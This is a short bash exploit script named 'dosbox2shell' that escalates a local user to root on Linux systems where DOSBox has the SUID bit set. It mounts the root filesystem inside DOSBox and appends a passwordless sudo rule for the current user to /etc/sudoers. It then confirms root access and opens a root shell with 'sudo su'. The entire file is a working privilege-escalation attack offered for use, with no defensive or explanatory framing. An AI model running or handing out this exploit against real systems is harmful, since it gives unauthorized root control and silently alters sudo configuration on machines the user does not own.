#!/bin/bash
echo "dosbox2shell | Jonah Owen | v1.0"
dosbox=$(type -p dosbox)
if [ -u "$dosbox" ]; then
    echo "[+] Dosbox has SUID bit set"
else
    echo "[-] Dosbox does not have SUID bit set"
    exit 1
fi
user=$(whoami)
$dosbox -c 'mount c /' -c "echo $user ALL=(ALL:ALL) NOPASSWD: ALL >>c:\\etc\\sudoers" -c exit > /dev/null 2>&1
echo "[+] Adding user to /etc/sudoers"
if [ "$(sudo -n whoami)" == "root" ]; then
    echo "[+] You are root :)"
else
    echo "[-] Exploit failed" 
    exit 1
fi
sudo su